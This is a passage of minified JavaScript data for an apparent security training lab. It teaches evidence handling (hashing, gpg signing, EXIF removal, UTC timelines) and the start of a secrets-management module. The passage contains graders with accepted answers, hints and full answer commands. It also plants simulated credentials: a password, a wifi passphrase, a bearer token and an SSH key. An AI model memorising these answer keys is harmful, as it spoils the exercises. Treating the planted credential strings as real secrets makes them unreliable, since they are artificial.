mode(/home/learner/engagements/2026-11-northpier/evidence/IMG_2041.jpg, 440) && mode(/home/learner/engagements/2026-11-northpier/evidence/shot-login.png, 440) && mode(/home/learner/engagements/2026-11-northpier/evidence/scan.txt, 440) || mode(/home/learner/engagements/2026-11-northpier/evidence/IMG_2041.jpg, 400) && mode(/home/learner/engagements/2026-11-northpier/evidence/shot-login.png, 400) && mode(/home/learner/engagements/2026-11-northpier/evidence/scan.txt, 400)",see:{t:"Originals",id:"s-originals"},near:[{k:"cmd",re:"^chmod .*[+]x",fl:"",html:"They need no right to be executed. Take away writing: <code>a-w</code>."},{k:"if",cond:"mode(/home/learner/engagements/2026-11-northpier/evidence/scan.txt, 444) && !mode(/home/learner/engagements/2026-11-northpier/evidence/IMG_2041.jpg, 444)",html:"Do it for all three files."}],hints:["<code>chmod</code> with <code>a-w</code>: all, minus writing.","<code>chmod a-w evidence/*</code>"],learnHtml:"Now nobody writes into them by accident, neither a tool nor you at eleven at night. You could take it back at any time. It is a seat belt, not a lock.",answer:{cmds:["chmod a-w evidence/*"]},titleHtml:"These are originals now. Take away the right to write from all three, also from yourself"},{id:"sums",title:"Write the SHA-256 of all three into `evidence/SHA256SUMS`",type:"simulated_state",condition:"sums(/home/learner/engagements/2026-11-northpier/evidence/SHA256SUMS, /home/learner/engagements/2026-11-northpier/evidence)",see:{t:"Originals",id:"s-originals"},near:[{k:"if",cond:"exists(/home/learner/engagements/2026-11-northpier/evidence/SHA256SUMS)",html:"The list is there. Does it contain all three files, with their current hashes?"},{k:"if",cond:"exists(/home/learner/engagements/2026-11-northpier/SHA256SUMS)",html:"The list lies one folder too high. Move it into <code>evidence</code>, or make it there."}],hints:["Go into the folder with <code>cd evidence</code>.","<code>sha256sum *.*</code> prints one line for each file. Send it into <code>SHA256SUMS</code>.","<code>cd evidence &amp;&amp; sha256sum *.* &gt; SHA256SUMS</code>"],learnHtml:"From today, everybody can check that these files are the same. Make the list inside the folder, so that it holds only names and no paths.",answer:{cmds:["cd evidence","sha256sum *.* > SHA256SUMS"]},titleHtml:"Write the SHA-256 of all three into <code>evidence/SHA256SUMS</code>"},{id:"sign",title:"Sign this list with your gpg key as a readable text. That makes `SHA256SUMS.asc`",type:"simulated_state",condition:"has(/home/learner/engagements/2026-11-northpier/evidence/SHA256SUMS.asc, /BEGIN PGP SIGNED MESSAGE[\\s\\S]*IMG_2041\\.jpg[\\s\\S]*BEGIN PGP SIGNATURE/)",see:{t:"Originals",id:"s-originals"},near:[{k:"cmd",re:"gpg (--detach-sign|-b|-ab)",fl:"",html:"That makes a separate signature, which is fine as well. Here we want one file that a person can read: <code>--clear-sign</code>."},{k:"cmd",re:"gpg (-s|--sign)",fl:"",html:"That packs the list into a file that nobody can read. Use <code>--clear-sign</code>."}],hints:["<code>gpg</code> can write the text and the signature into one readable file.","The option is <code>--clear-sign</code>.","<code>gpg --clear-sign SHA256SUMS</code>"],learnHtml:"You could still change a file and then make a new list. With a signature, the list belongs to this day and to you. Even better: also send it to the client.",answer:{cmds:["gpg --clear-sign SHA256SUMS"]},titleHtml:"Sign this list with your gpg key as a readable text. That makes <code>SHA256SUMS.asc</code>"},{id:"when",title:"Ask the photo `IMG_2041.jpg` with `exiftool`. At what time was it taken, in **UTC**?",type:"answer_submitted",prompt:"Hours and minutes",accept:["15:20","15:20:05","15:20 UTC","15:20:05 UTC"],see:{t:"Hidden data",id:"s-hidden-data"},near:[{k:"ans",v:"16:20",html:"That is the local time. The offset is +01:00, so UTC is one hour earlier."},{k:"ans",v:"17:20",html:"The wrong direction. +01:00 means that the local clock is ahead of UTC."},{k:"ans",v:"15:21",html:"That is the time when the file was last changed. The camera noted the moment of the picture one minute earlier."}],hints:["<code>exiftool FILE</code> shows everything. Look for &quot;Date/Time Original&quot; and &quot;Offset Time Original&quot;.","16:20:05 with an offset of +01:00. The clock on the wall is one hour ahead of UTC.","One hour less: <strong>15:20</strong> UTC."],learnHtml:"A camera writes local time. Whether that is London or Berlin stands in another field, if the camera knows it at all.",answer:{v:"15:20"},titleHtml:"Ask the photo <code>IMG_2041.jpg</code> with <code>exiftool</code>. At what time was it taken, in <strong>UTC</strong>?"},{id:"where",title:"The photo also says who took it and where. Which degree of latitude is it? Whole degrees are enough",type:"answer_submitted",prompt:"Degrees",accept:["51","51 N","51 degrees","51° N","51 deg"],see:{t:"Hidden data",id:"s-hidden-data"},near:[{k:"ans",v:"2",html:"That is the longitude, 2 degrees west. The latitude comes first."},{k:"ans",v:"27",html:"Those are the minutes. The degrees stand in front of them."}],hints:["Look for the lines that begin with GPS.","<code>exiftool -GPSLatitude FILE</code> shows only this one.","It is <strong>51</strong> degrees north. The photo was taken in the west of England."],learnHtml:"Whoever gets this photo knows the name of your colleague and where he stood, exact to a few metres. Now think of a photo from the server room of a client.",answer:{v:"51"},titleHtml:"The photo also says who took it and where. Which degree of latitude is it? Whole degrees are enough"},{id:"strip",title:"For the report, make a copy `report/photo.jpg` that tells nothing about camera, person and place. The original stays as it is",type:"simulated_state",condition:"nometa(/home/learner/engagements/2026-11-northpier/report/photo.jpg) && metaLike(/home/learner/engagements/2026-11-northpier/evidence/IMG_2041.jpg, /Artist=Simon/)",see:{t:"Hidden data",id:"s-hidden-data"},near:[{k:"if",cond:"nometa(/home/learner/engagements/2026-11-northpier/evidence/IMG_2041.jpg)",html:"You have cleaned the original! The hash no longer fits. There may be a file <code>IMG_2041.jpg_original</code>, or copy it again from the inbox with <code>cp -p</code>."},{k:"if",cond:"exists(/home/learner/engagements/2026-11-northpier/report/photo.jpg)",html:"The copy is there, but it still talks. <code>exiftool -all= -overwrite_original report/photo.jpg</code> cleans it."}],hints:["<code>exiftool -all=</code> removes everything. <code>-o</code> names the new file.","You are perhaps still in the folder <code>evidence</code>. From the folder of the job, the paths are <code>evidence/IMG_2041.jpg</code> and <code>report/photo.jpg</code>.","<code>cd ~/engagements/2026-11-northpier</code>, then <code>exiftool -all= -o report/photo.jpg evidence/IMG_2041.jpg</code>"],learnHtml:"The report needs the picture and not the story behind it. So you clean a copy, and the original stays in the evidence, with its hash.",answer:{cmds:["cd ~/engagements/2026-11-northpier","exiftool -all= -o report/photo.jpg evidence/IMG_2041.jpg"]},titleHtml:"For the report, make a copy <code>report/photo.jpg</code> that tells nothing about camera, person and place. The original stays as it is"},{id:"template",title:"Simon has used an old report as a template. Which other client does `~/inbox/report-draft.pdf` name in its hidden data?",type:"answer_submitted",prompt:"Client",accept:["Westmoor University","Westmoor","University of Westmoor"],see:{t:"Hidden data",id:"s-hidden-data"},near:[{k:"ans",v:"Northpier",html:"That is the client of today. Another name stands in the title."},{k:"ans",v:"Simon Grant",html:"He is the author. Which client does the title name?"}],hints:["<code>exiftool ~/inbox/report-draft.pdf</code>","Look at the line Title.","It says &quot;Test report <strong>Westmoor University</strong>&quot;."],learnHtml:"A template saves an hour, and it brings the past along. The visible text is about Northpier. The title in the properties of the file is not.",answer:{v:"Westmoor University"},titleHtml:"Simon has used an old report as a template. Which other client does <code>~/inbox/report-draft.pdf</code> name in its hidden data?"},{id:"pdf",title:"Put a cleaned copy of the draft into `report/draft.pdf`, without title, author and program",type:"simulated_state",condition:"nometa(/home/learner/engagements/2026-11-northpier/report/draft.pdf) && !metaLike(/home/learner/engagements/2026-11-northpier/report/draft.pdf, /Westmoor/)",see:{t:"Hidden data",id:"s-hidden-data"},near:[{k:"if",cond:"metaLike(/home/learner/engagements/2026-11-northpier/report/draft.pdf, /Author|Creator/)",html:"Some of it is still there. <code>-all=</code> takes everything."},{k:"cmd",re:"exiftool -Title=",fl:"",html:"The title is gone, but not the author and the program. <code>-all=</code> takes everything."}],hints:["The same command as for the photo.","<code>exiftool -all= -o report/draft.pdf ~/inbox/report-draft.pdf</code>"],learnHtml:"The client would now know for whom you have worked before, and next year somebody else would know about him.",answer:{cmds:["exiftool -all= -o report/draft.pdf ~/inbox/report-draft.pdf"]},titleHtml:"Put a cleaned copy of the draft into <code>report/draft.pdf</code>, without title, author and program"},{id:"alarm",title:"The alarm of the client: 16:21 on 17 November, in local time, which is UTC+1. Which of our programs was running then? See `~/inbox/commands.log`",type:"answer_submitted",prompt:"Program",accept:["tidescan"],see:{t:"One clock",id:"s-one-clock"},near:[{k:"ans",v:"restic",html:"That one ran at 16:21 UTC. The client means 16:21 on his own clock, one hour earlier."},{k:"ans",v:"curl",html:"The first curl was at 14:01, and the second came after the alarm. Look around 15:21 UTC."},{k:"ans",v:"keel",html:"That was at 13:58 UTC, more than an hour before."}],hints:["16:21 at UTC+1 is 15:21 in UTC. Let <code>date</code> do it if you are not sure: <code>date -u -d &#39;2026-11-17 16:21 +0100&#39;</code>.","Which command in <code>commands.log</code> had started shortly before 15:21?","At 15:20:47, <strong>tidescan</strong> started, with 60 requests in a second. Yes, that was us."],learnHtml:"The question from Rachel. The client means the clock on his wall. Our log is in UTC, and it says so in the first line.",answer:{v:"tidescan"},titleHtml:"The alarm of the client: 16:21 on 17 November, in local time, which is UTC+1. Which of our programs was running then? See <code>~/inbox/commands.log</code>"},{id:"ask",title:"**Case Desk**: the client asks six things. What do you answer?",type:"simulated_state",condition:"deck(ask)",see:{t:"Notes that help in three weeks",id:"s-notes-that-help-in-three-weeks"},near:[{k:"if",cond:"deck.ask == no",html:"Some answers need another look. The reason stands on the cards."}],hints:["Open the <strong>Case Desk</strong>. Ask for each question: is it about him, about somebody else, or about single persons?","Raw output is a map of all weak points. It belongs to him, but not into a normal mail.","Gladly: times and addresses, your traces, the proof with the hash. By a safe way: the raw output. No: the competitor, and the names of people who clicked."],learnHtml:"The client may ask nearly everything about his own test. About others he gets nothing, and what is dangerous goes by a safe way.",answer:{steps:["Gladly: times and addresses, your traces, the proof with the hash.","By a safe way: the raw output.","No: the competitor, and the names of people who clicked."]},titleHtml:"<strong>Case Desk</strong>: the client asks six things. What do you answer?"}],flags:[],quiz:[{id:"q1",prompt:"Why do you copy evidence with `cp -p`?",options:["It encrypts the copy","It makes the copy read-only, so that nobody can change it","It copies faster than `cp` alone","The copy keeps the time of the last change"],correct:3,explanation:"Without `-p`, the copy carries the time of copying, and a piece of the story is lost. `rsync -a` and `tar` keep it as well.",promptHtml:"Why do you copy evidence with <code>cp -p</code>?",optionsHtml:["It encrypts the copy","It makes the copy read-only, so that nobody can change it","It copies faster than <code>cp</code> alone","The copy keeps the time of the last change"],explHtml:"Without <code>-p</code>, the copy carries the time of copying, and a piece of the story is lost. <code>rsync -a</code> and <code>tar</code> keep it as well."},{id:"q2",prompt:"What does a signed list of hashes prove, months later?",options:["That the weakness was real, and that the client has seen it","That the files are the same as on the day when you signed","That nobody has read the files"],correct:1,explanation:"The hash binds the content, the signature binds you. If you send the list to the client on the same day, even you cannot change it any more.",promptHtml:"What does a signed list of hashes prove, months later?",optionsHtml:["That the weakness was real, and that the client has seen it","That the files are the same as on the day when you signed","That nobody has read the files"],explHtml:"The hash binds the content, the signature binds you. If you send the list to the client on the same day, even you cannot change it any more."},{id:"q3",prompt:"A screenshot goes into the report. What do you check first?",options:["If it is large and sharp enough to be printed on a full page of the report","Hidden data, other tabs, names of people, and the clock in the corner","That it was made with an expensive camera"],correct:1,explanation:"A picture shows more than you meant. Tabs of other clients, a mail that pops up, a real name in a table: all that has been in reports before.",promptHtml:"A screenshot goes into the report. What do you check first?",optionsHtml:["If it is large and sharp enough to be printed on a full page of the report","Hidden data, other tabs, names of people, and the clock in the corner","That it was made with an expensive camera"],explHtml:"A picture shows more than you meant. Tabs of other clients, a mail that pops up, a real name in a table: all that has been in reports before."},{id:"q4",prompt:"In a photo stands `2026:11:17 16:20:05`, and nothing about a time zone. What do you know?",options:["Nothing at all","The time that the camera believed, in an unknown zone","The time in UTC, because cameras always write UTC into EXIF"],correct:1,explanation:"EXIF stores local time. Only newer cameras add the offset. And the clock of a camera is often wrong: take a photo of an exact clock at the beginning.",promptHtml:"In a photo stands <code>2026:11:17 16:20:05</code>, and nothing about a time zone. What do you know?",optionsHtml:["Nothing at all","The time that the camera believed, in an unknown zone","The time in UTC, because cameras always write UTC into EXIF"],explHtml:"EXIF stores local time. Only newer cameras add the offset. And the clock of a camera is often wrong: take a photo of an exact clock at the beginning."},{id:"q5",prompt:"Where does the original of a screenshot belong after you have blacked out something for the report?",options:["Into the report, as an attachment","It stays unchanged in the evidence, and only the copy is edited","It is deleted, because the new one is better and holds no secrets"],correct:1,explanation:"Never edit an original. The hash would no longer fit, and nobody could check any more what was really there.",promptHtml:"Where does the original of a screenshot belong after you have blacked out something for the report?",optionsHtml:["Into the report, as an attachment","It stays unchanged in the evidence, and only the copy is edited","It is deleted, because the new one is better and holds no secrets"],explHtml:"Never edit an original. The hash would no longer fit, and nobody could check any more what was really there."}],groups:[{title:"A place for everything",checks:["tree","note"]},{title:"Originals",checks:["copy","lock","sums","sign"]},{title:"What files tell",checks:["when","where","strip","template","pdf"]},{title:"Was that us?",checks:["alarm","ask"]}],walk:`<ol>
<li><code>mkdir -p</code> with braces.</li>
<li>One line with <code>date -u</code> into the notes of today.</li>
<li><code>cp -p</code> three files into <code>evidence</code>.</li>
<li><code>chmod a-w evidence/*</code>.</li>
<li><code>cd evidence</code>, <code>sha256sum *.* &gt; SHA256SUMS</code>.</li>
<li><code>gpg --clear-sign SHA256SUMS</code>.</li>
<li><code>exiftool</code> on the photo: time and offset.</li>
<li>The position.</li>
<li><code>exiftool -all= -o report/photo.jpg ...</code></li>
<li><code>exiftool</code> on the draft.</li>
<li>A cleaned copy of the draft.</li>
<li>16:21 at UTC+1 is 15:21 UTC. Read the log.</li>
<li>Case Desk: six questions of a client.</li>
</ol>
`,lessonHtml:`<p>In module 25 you collected evidence with a ready-made notebook. In real life, you have a folder, a terminal, and a colleague who throws everything into <code>~/inbox</code>. This lab shows how to build order out of plain files, how to prove that nothing was changed, and what pictures and documents tell about you behind your back.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>A folder structure that everybody in the team understands</li>
<li>How to keep originals, and prove that they are originals</li>
<li>What hidden data is in photos and documents, and how to remove it</li>
<li>How to bring times from several sources onto one clock</li>
</ul>
<h2 id="s-the-same-folders-every-time">The same folders every time</h2>
<pre><code>engagements/2026-11-northpier/
  notes/       one file for each day
  evidence/    originals, never changed
  logs/        output of tools, recordings of the terminal
  report/      cleaned copies and the text
  scope.txt, permission.pdf
</code></pre>
<p>Date first in the name, year before month before day: then the list sorts itself. <code>mkdir -p</code> makes a whole path at once, and braces repeat a part:</p>
<pre><code class="language-bash">mkdir -p ~/engagements/2026-11-northpier/{notes,evidence,logs,report}
</code></pre>
<h2 id="s-notes-that-help-in-three-weeks">Notes that help in three weeks</h2>
<p>One file for each day, one line for each thing you do, with the <strong>time in UTC</strong>, what, where, and the result. Also write down what did <strong>not</strong> work, everything that you created or changed at the client, and every telephone call.</p>
<pre><code>09:15 UTC  sorted the evidence of yesterday, hashes in evidence/SHA256SUMS
09:40 UTC  keel on stage, ports 22 and 443 open, see logs/keel-0940.txt
</code></pre>
<p>Let the computer write the time:</p>
<pre><code class="language-bash">echo &quot;$(date -u +%H:%M) UTC  sorted the evidence&quot; &gt;&gt; notes/$(date -u +%F).md
</code></pre>
<h2 id="s-originals">Originals</h2>
<p>An <strong>original</strong> is the file as it came from the tool or the camera. The rules:</p>
<ol>
<li>Copy with <code>cp -p</code>, so that the time of the last change stays.</li>
<li>Take away the right to write: <code>chmod a-w</code>. That is a seat belt, not a lock: you own the file and could undo it. But it stops accidents.</li>
<li>Make the hashes on the same day: <code>sha256sum *.* &gt; SHA256SUMS</code>.
With <code>*</code> alone, the list would contain a line about itself on the second run, and the check of that line fails.</li>
<li>Sign the list, or send it to somebody else. <code>gpg --clear-sign SHA256SUMS</code> writes <code>SHA256SUMS.asc</code>, which has the readable list and your signature in one file.</li>
<li>Work only on copies.</li>
</ol>
<p>If a case could end in court, there is one more rule, the <strong>chain of custody</strong>: a list of who had the evidence, from when to when, and where it was kept.</p>
<h2 id="s-hidden-data">Hidden data</h2>
<p>A file knows more than it shows. <strong>EXIF</strong> data in photos hold the camera, the time, often the place and a name. PDF and office documents hold author, program, title and dates. <code>exiftool</code> reads them all:</p>
<pre><code class="language-bash">exiftool photo.jpg                     # everything
exiftool -s -time:all photo.jpg        # all times, with short names
exiftool -n -GPSPosition photo.jpg     # the place, as plain numbers
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Tag</th>
<th>What it tells</th>
</tr>
</thead>
<tbody><tr>
<td><code>DateTimeOriginal</code></td>
<td>when the picture was taken, in <strong>local time</strong></td>
</tr>
<tr>
<td><code>OffsetTimeOriginal</code></td>
<td>the difference to UTC, if the camera knows it. <code>+01:00</code> means: take one hour away to get UTC</td>
</tr>
<tr>
<td><code>GPSPosition</code></td>
<td>the place, often exact to a few metres</td>
</tr>
<tr>
<td><code>Artist</code>, <code>Author</code></td>
<td>a name</td>
</tr>
<tr>
<td><code>Title</code>, <code>Creator</code></td>
<td>in documents, often left over from the template</td>
</tr>
</tbody></table></div>
<p>That helps you twice. Files on the website of a client tell you names, programs and even folder names. And your own report tells the client the same about you. An old report used as a template, with the name of another client still in the title, has cost firms a contract.</p>
<p>Remove everything from a <strong>copy</strong>:</p>
<pre><code class="language-bash">exiftool -all= -o report/photo.jpg evidence/IMG_2041.jpg
</code></pre>
<p><code>-o</code> writes a new file. Without it, exiftool changes the file itself and keeps the old one as <code>IMG_2041.jpg_original</code>. With <code>-overwrite_original</code> it keeps nothing.</p>
<p>Two warnings:</p>
<ul>
<li>In a real <strong>PDF</strong>, exiftool only hides the old data. They can be brought back. The maker of the tool says so himself. Export the document again without them, or rebuild the file afterwards with <code>qpdf --linearize</code>. In this simulation they are really gone.</li>
<li>Hidden data is only the invisible part. Look at the picture itself: other tabs, a clock, a name on a note at the screen.</li>
</ul>
<h2 id="s-one-clock">One clock</h2>
<p>&quot;There was an alarm at 16:21.&quot; Whose 16:21? Before you compare logs, bring all of them to UTC. <code>date</code> does it:</p>
<pre><code class="language-bash">date -u -d &#39;2026-11-17 16:21 +0100&#39;
</code></pre>
<p>The text after <code>-d</code> holds the date, the time, and the zone. In winter, central Europe is <code>+0100</code> and Britain <code>+0000</code>, in summer both have one hour more. Better than a guess: ask the client which zone his log uses.</p>
<p>A few seconds or a minute of difference are normal. A clock that is not set by the network can be wrong by much more, so write down the difference at the beginning of a test.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://exiftool.org/" target="_blank" rel="noopener noreferrer">ExifTool by Phil Harvey</a></li>
<li><a href="https://csrc.nist.gov/pubs/sp/800/86/final" target="_blank" rel="noopener noreferrer">NIST SP 800-86, Guide to Integrating Forensic Techniques into Incident Response</a></li>
<li><a href="https://www.rfc-editor.org/rfc/rfc3227" target="_blank" rel="noopener noreferrer">RFC 3227, Guidelines for Evidence Collection and Archiving</a></li>
</ul>
`,module:"32-toolkit"},{schema_version:1,id:"10-secrets",title:"Passwords, keys and tokens",summary:"Get the secrets out of your notes and into a password manager, make one SSH key for each client, and throw old keys away.",track:"core",difficulty:"intermediate",estimated_minutes:55,tags:["password manager","pass","ssh","tokens","totp","secrets"],objectives:["Keep every password in one encrypted store","Use one protected SSH key for each client","Find secrets in notes and know what a scanner misses","Recognise a token that can do too much"],standards:{mitre_attack:["T1552.001","T1552.004"],cwe:["CWE-256","CWE-312","CWE-798"],nist:["SP 800-63B"],cis:["Control 5","Control 6"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["crypto","toolbox"],world:{admin:!0,host:"kestrel",ip:"10.30.2.23"},start:"/home/learner",apps:["terminal","casedesk","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From Helen Carter",body:"If your laptop were stolen tonight: which passwords of our clients would be on it, in plain text? Please find out before a thief does. The notes are a good place to begin.",icon:"casedesk"},crypto:{make:[{gpgkey:"@me",uid:"Learner <learner@saltmarsh.example>",ago:60}]},remotes:{jump01:{ip:"10.30.7.5",files:[{path:"/home/tester",dir:!0,owner:"tester"}],users:{tester:{uid:1201,password:"shellschool",home:"/home/tester",keep:!0}}}},toolbox:{mykey:"@me",decks:[{id:"place",title:"Where does it belong?",head:"Seven secrets",intro:"Everything that opens a door is a secret. Where is its place?",choices:["Password manager","On a piece of paper in a safe","Nowhere. Delete it"],cards:[{id:"portal",text:"The password for the test portal of a client. The job runs for two more weeks.",a:"Password manager",no:"You need it every day, and it must be encrypted. In the manager it lies in the folder of this client, and is deleted with it.",why:"In the folder of the client, so that it goes when he goes."},{id:"master",text:"The passphrase of the password manager itself.",a:"On a piece of paper in a safe",no:"You cannot lock the key into the box that it opens. Learn it by heart, and keep a copy where a burglar of your computer does not come.",why:"In your head, and for an emergency on paper, in another place than the computer."},{id:"old",text:"The SSH key for a client whose test ended in spring.",a:"Nowhere. Delete it",no:"It opens a door that you may no longer use. Delete it, and remind the client to remove the public part.",why:"And tell the client which public key he can remove."},{id:"codes",text:"The recovery codes for the second factor of your mail account.",a:"On a piece of paper in a safe",no:"If your phone and your laptop are both gone, they must still be somewhere. Not on the laptop.",why:"They are for the day on which everything else is gone."},{id:"chat",text:"A password that a colleague has sent you in the chat.",a:"Password manager",no:"You need it, so store it properly. Then ask him to change it, because the chat remembers it for years.",why:"Store it, let it be changed, and next time use a safe way."},{id:"test",text:"The password of the test account that you made for yourself at a client, after the report was accepted.",a:"Nowhere. Delete it",no:"The account has to go first, and then the password. A forgotten test account is a real hole.",why:"First the account at the client, then the entry."},{id:"token",text:"A token for the interface of your own ticket system. A script needs it every night.",a:"Password manager",no:"Not in the script, and not in a file beside it. The script can ask the manager or the keyring of the system.",why:"The script fetches it when it runs."}]}]},files:[{path:"/home/learner/notes/northpier.md",age:1,content:`# Northpier

- test system: https://stage.northpier.example/
- account: agent-a
- password = "Marsh-Gull-61-Kelp"
- the wifi in the office is called NP-Guest, and the word for it is seagull-7-teacup
- berth plan comes on Friday
`},{path:"/home/learner/notes/tickets.md",age:9,content:`# Our ticket system

curl -H "Authorization: Bearer byp_4Rn8wQz2LkXv7TmHc5Yb9GdPs3Ja6Fe1UoNi" https://tickets.saltmarsh.example/api
`},{path:"/home/learner/notes/reading.md",age:30,content:`# To read

- the new edition of the testing guide
- tidetables, for the weekend
`},{path:"/home/learner/notes/tokens.csv",age:3,content:`name,rights,expires,last_used
laptop-sync,read: notes,2026-12-31,2026-11-17
ci-build,write: one repository,2027-01-15,2026-11-18
simon-test,everything,never,2025-02-11
report-bot,read: templates,2026-12-01,2026-11-16
`},{path:"/home/learner/.ssh",dir:!0,mode:"700"},{path:"/home/learner/.ssh/westmoor",mode:"600",age:200,content:`-----BEGIN OPENSSH PRIVATE KEY-----
eyJzaW11bGF0ZWQiOnRydWUsInR5cGUiOiJlZDI1NTE5IiwiYmxvYiI6IkFBQUFDM056YU
MxbFpESTFOVEU1QUFBQUlXZXN0bW9vcktleU9mU3ByaW5nMjAyNkFBQUFBQUFBQUFBQUFB
QUFBQUFBIiwiY29tbWVudCI6ImxlYXJuZXIgd2VzdG1vb3IgMjAyNi0wMyIsImxvY2siOm
51bGx9
-----END OPENSSH PRIVATE KEY-----
`},{path:"/home/learner/.ssh/westmoor.pub",age:200,content:`ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIWestmoorKeyOfSpring2026AAAAAAAAAAAAAAAAAAAA learner westmoor 2026-03
`}]},checks:[{id:"scan",title:"Let `gitleaks` look through the folder `~/notes`. How many secrets does it find?",type:"answer_submitted",prompt:"Number",accept:["2","two"],see:{t:"Search yourself first",id:"s-search-yourself-first"},near:[{k:"ans",v:"1",html:"Look at the last line of the output, or count the lines that begin with &quot;Finding&quot;."},{k:"ans",v:"3",html:"There really are three secrets, but the program finds fewer. The next task is about the one it misses."}],hints:["<code>gitleaks dir FOLDER -v</code> shows every finding with file and line.","<code>gitleaks dir notes -v</code>, and look at the last line.","It finds <strong>2</strong>: a password in northpier.md and a token in tickets.md."],learnHtml:"Put yourself in the place of somebody who has your laptop. He would search exactly like this, and it takes him a second.",answer:{v:"2"},titleHtml:"Let <code>gitleaks</code> look through the folder <code>~/notes</code>. How many secrets does it find?"},{id:"miss",title:"It has missed one, because it does not look like a secret. Read `northpier.md` yourself. Which one?",type:"answer_submitted",prompt:"The secret",accept:["seagull-7-teacup"],see:{t:"Search yourself first",id:"s-search-yourself-first"},near:[{k:"ans",v:"NP-Guest",html:"That is the name of the wifi. What is the word for it?"},{k:"ans",v:"Marsh-Gull-61-Kelp",html:"That one was found by gitleaks. There is another one below it."}],hints:["<code>cat notes/northpier.md</code>","It is about the wifi in the office of the client.","The word is <strong>seagull-7-teacup</strong>."],learnHtml:"A program looks for patterns, a thief reads. One line in the notes is a whole sentence, and a password hides in it.",answer:{v:"seagull-7-teacup"},titleHtml:"It has missed one, because it does not look like a secret. Read <code>northpier.md</code> yourself. Which one?"},{id:"init",title:"Set up the password store: `pass init`, with the address of your gpg key, `learner@saltmarsh.example`",type:"simulated_state",condition:"has(/home/learner/.password-store/.gpg-id, /learner@saltmarsh\\.example/)",see:{t:"A password manager",id:"s-a-password-manager"},near:[{k:"if",cond:"exists(/home/learner/.password-store/.gpg-id) && !has(/home/learner/.password-store/.gpg-id, /learner@saltmarsh/)",html:"There is no key for this name. <code>gpg -K</code> shows your keys. Do it again with the right address."}],hints:["The command is <code>pass init</code>, followed by the address.","<code>pass init learner@saltmarsh.example</code>"],learnHtml:"<code>pass</code> encrypts every entry with your gpg key, so it wants to know which one. You have a key already, for the address of your work.",answer:{cmds:["pass init learner@saltmarsh.example"]},titleHtml:"Set up the password store: <code>pass init</code>, with the address of your gpg key, <code>learner@saltmarsh.example</code>"},{id:"insert",title:"Put the password of the test portal into the store, as `northpier/portal`",detail:"`pass insert` asks for it twice. It is in the notes, without the quotation marks.",type:"simulated_state",condition:"passLike(northpier/portal, /^Marsh-Gull-61-Kelp\\n/)",see:{t:"A password manager",id:"s-a-password-manager"},near:[{k:"if",cond:"inpass(northpier/portal) && !passLike(northpier/portal, /^Marsh-Gull-61-Kelp\\n/)",html:"An entry is there, but it is not the password from the notes. Without quotation marks: Marsh-Gull-61-Kelp. Do it again, and say y to overwrite."},{k:"if",cond:"inpass(portal)",html:"The entry lies outside of the folder. Its name shall be <code>northpier/portal</code>."},{k:"cmd",re:"echo .*\\| *pass insert",fl:"",html:"It works, but now the password stands in your history. Let <code>pass insert</code> ask you."}],hints:["<code>pass insert NAME</code> asks twice for the password. You do not see what you type.","The password stands in <code>notes/northpier.md</code>, between the quotation marks: Marsh-Gull-61-Kelp.","Type <code>pass insert northpier/portal</code>, then <code>Marsh-Gull-61-Kelp</code>, and the same once more."],learnHtml:"The name with a slash makes a folder for the client. When the job is over, you delete the folder.",answer:{steps:["Type <code>pass insert northpier/portal</code>, then <code>Marsh-Gull-61-Kelp</code>, and the same once more."]},titleHtml:"Put the password of the test portal into the store, as <code>northpier/portal</code>",detailHtml:"<code>pass insert</code> asks for it twice. It is in the notes, without the quotation marks."},{id:"gen",title:"Let `pass` invent a new password with 24 characters for `northpier/report-archive`",type:"simulated_state",condition:"passLike(northpier/report-archive, /^\\S{24}\\n/)",see:{t:"A password manager",id:"s-a-password-manager"},near:[{k:"if",cond:"inpass(northpier/report-archive)",html:"It exists, but it does not have 24 characters. <code>pass generate -f northpier/report-archive 24</code> makes a new one."}],hints:["<code>pass generate NAME LENGTH</code>","<code>pass generate northpier/report-archive 24</code>"],learnHtml:"For everything new, let the program choose. You never have to see or type this password, so it can be as ugly as it likes.",answer:{cmds:["pass generate northpier/report-archive 24"]},titleHtml:"Let <code>pass</code> invent a new password with 24 characters for <code>northpier/report-archive</code>"},{id:"clean",title:"Now take the secrets out of the two notes. Write instead where they are, for example `password: pass northpier/portal`",type:"simulated_state",condition:"noleak(/home/learner/notes) && !has(/home/learner/notes/northpier.md, /Marsh-Gull/) && !has(/home/learner/notes/northpier.md, /seagull-7/) && !has(/home/learner/notes/tickets.md, /byp_/) && has(/home/learner/notes/northpier.md, /pass northpier\\/portal/)",see:{t:"Search yourself first",id:"s-search-yourself-first"},near:[{k:"if",cond:"noleak(/home/learner/notes) && has(/home/learner/notes/northpier.md, /seagull-7/)",html:"gitleaks is satisfied, but you know better: the word for the wifi is still there."},{k:"if",cond:"!has(/home/learner/notes/northpier.md, /Marsh-Gull/) && has(/home/learner/notes/tickets.md, /byp_/)",html:"northpier.md is clean. Now the token in tickets.md."},{k:"if",cond:"noleak(/home/learner/notes) && !has(/home/learner/notes/northpier.md, /pass northpier\\/portal/)",html:"The secrets are gone. Write into northpier.md where the password is: <code>pass northpier/portal</code>."}],hints:["In <code>northpier.md</code>, replace the line with the password by <code>- password: pass northpier/portal</code>, and change the line with the wifi.","In <code>tickets.md</code>, the token has to go. <code>$(pass show team/tickets)</code> could stand in its place.","<code>nano notes/northpier.md</code> and <code>nano notes/tickets.md</code>. Or use <code>sed -i</code>, as in the answer."],learnHtml:"Now the notes may forget. They only say where the secret is. The word for the wifi goes into the store as well, or away, but not into the notes.",answer:{cmds:["sed -i 's/^- password = .*/- password: pass northpier\\/portal/; s/, and the word for it is .*/, see pass northpier\\/wifi/' notes/northpier.md","sed -i 's/byp_[A-Za-z0-9]*/$(pass show team\\/tickets)/' notes/tickets.md"]},titleHtml:"Now take the secrets out of the two notes. Write instead where they are, for example <code>password: pass northpier/portal</code>"},{id:"key",title:"Make an SSH key for this client only: type ed25519, file `~/.ssh/northpier`, with a passphrase",type:"simulated_state",condition:"keylocked(/home/learner/.ssh/northpier) && has(/home/learner/.ssh/northpier.pub, /^ssh-ed25519 /)",see:{t:"One SSH key for each client",id:"s-one-ssh-key-for-each-client"},near:[{k:"if",cond:"exists(/home/learner/.ssh/northpier) && 